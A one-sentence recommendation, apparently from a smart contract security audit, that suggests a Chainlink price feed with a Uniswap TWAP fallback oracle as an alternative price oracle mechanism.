Consider using a different price oracle mechanism, like a Chainlink price feed with a Uniswap TWAP fallback oracle.
